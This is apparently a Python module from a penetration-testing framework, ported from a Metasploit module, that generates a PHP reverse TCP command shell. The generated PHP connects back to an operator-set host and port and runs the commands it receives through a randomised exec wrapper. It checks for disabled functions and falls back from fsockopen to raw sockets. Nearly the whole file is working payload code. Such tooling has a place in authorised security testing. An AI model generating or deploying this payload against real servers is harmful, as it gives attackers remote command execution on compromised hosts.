import ipaddress
from collections.abc import Sequence

from extension.payload.php.base import PHPPayload
from libs.arch import ARCH_PHP
from libs.platform import PLATFORM_PHP
from libs.random_identifier import RandomIdentifierGenerator
from terasploit.module.payload import SINGLE, Payload


class TerasploitModule(Payload, PHPPayload):
    """PHP reverse TCP payload."""

    NAME: str = "PHP Command Shell, Reverse TCP (via PHP)"
    DESCRIPTION: str = "Reverse PHP connect back shell"
    AUTHOR: Sequence = ["egypt", "4steroth"]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.0"
    RANK: str = "normal"
    REFERENCES: Sequence = [
        ["MSF", "modules/payloads/singles/php/reverse_php.rb"],
    ]
    PAYLOAD_TYPE: str = SINGLE
    HANDLER = None
    ARCH: Sequence = [ARCH_PHP]
    PLATFORM: Sequence = [PLATFORM_PHP]
    OPTIONS: Sequence = ["LHOST", "LPORT"]

    def generate(self, ctx) -> bytes | str:
        """Generate PHP reverse TCP payload."""
        host: str = ctx.get_option("LHOST")
        port: int = ctx.get_option("LPORT")

        # Shared generator keeps variable names consistent across preamble + system block.
        vars_gen = RandomIdentifierGenerator(language="php")
        exec_func: str = vars_gen["exec_funcname"].lstrip("$")
        dis: str = "$" + vars_gen["disabled_varname"].lstrip("$")

        # IPv6-aware URI and socket_family, matching Ruby reference behavior.
        try:
            parsed = ipaddress.ip_address(host)
            is_ipv6 = parsed.version == 6
        except ValueError:
            is_ipv6 = False

        uri = f"tcp://[{host}]" if is_ipv6 else f"tcp://{host}"
        socket_family = "AF_INET6" if is_ipv6 else "AF_INET"

        preamble: str = self.php_preamble({"vars_generator": vars_gen, "disabled_varname": dis})
        system_block: str = self.php_system_block(
            {
                "vars_generator": vars_gen,
                "cmd_varname": "$c",
                "disabled_varname": dis,
                "output_varname": "$o",
            }
        )

        nofuncs = "no exec functions"

        # Command dispatch loop — identical logic used in both connection paths.
        # Defined once here to avoid duplication; interpolated into each branch below.
        def _cmd_loop(read_expr: str, write_fn: str, write_args_fn) -> str:
            """
            read_expr     : PHP expression that reads the next command (returns string or false)
            write_fn      : PHP function used to write output  (fwrite / socket_write)
            write_args_fn : callable(var) -> argument string for the write call
            """
            return "\n".join(
                [
                    f"  while($c={read_expr})" + "{",
                    "    $out = '';",
                    "    if(substr($c,0,3) == 'cd '){",
                    "      chdir(substr($c,3,-1));",
                    "    } else if (substr($c,0,4) == 'quit' || substr($c,0,4) == 'exit') {",
                    "      break;",
                    "    }else{",
                    f"      $out={exec_func}(substr($c,0,-1));",
                    "      if($out===false){",
                    f"        {write_fn}($s,'{nofuncs}');",
                    "        break;",
                    "      }",
                    "    }",
                    f"    {write_fn}({write_args_fn('$out')});",
                    "  }",
                ]
            )

        fsock_loop = _cmd_loop("fread($s,2048)", "fwrite", lambda v: f"$s,{v}")
        sockraw_loop = _cmd_loop("@socket_read($s,2048)", "@socket_write", lambda v: f"$s,{v},strlen({v})")

        shell = "\n".join(
            [
                preamble,
                f"$ipaddr='{host}';",
                f"$port={port};",
                "",
                # Randomized exec wrapper — isolates php_system_block behind a named function.
                # 'global $dis' makes the disabled-functions array visible inside the function scope.
                f"if(!function_exists('{exec_func}'))" + "{",
                f"  function {exec_func}($c)" + "{",
                f"    global {dis};",
                system_block,
                "    return $o;",
                "  }",
                "}",
                "",
                f"$nofuncs='{nofuncs}';",
                "",
                # Primary path: fsockopen (stream-based).
                f"if(is_callable('fsockopen')and!in_array('fsockopen',{dis}))" + "{",
                f'  $s=@fsockopen("{uri}",$port);',
                fsock_loop,
                "  fclose($s);",
                "}else{",
                # Fallback path: raw PHP socket API.
                f"  $s=@socket_create({socket_family},SOCK_STREAM,SOL_TCP);",
                "  @socket_connect($s,$ipaddr,$port);",
                "  @socket_write($s,'socket_create');",
                sockraw_loop,
                "  @socket_close($s);",
                "}",
            ]
        )

        return self.php_create_exec_stub(shell)
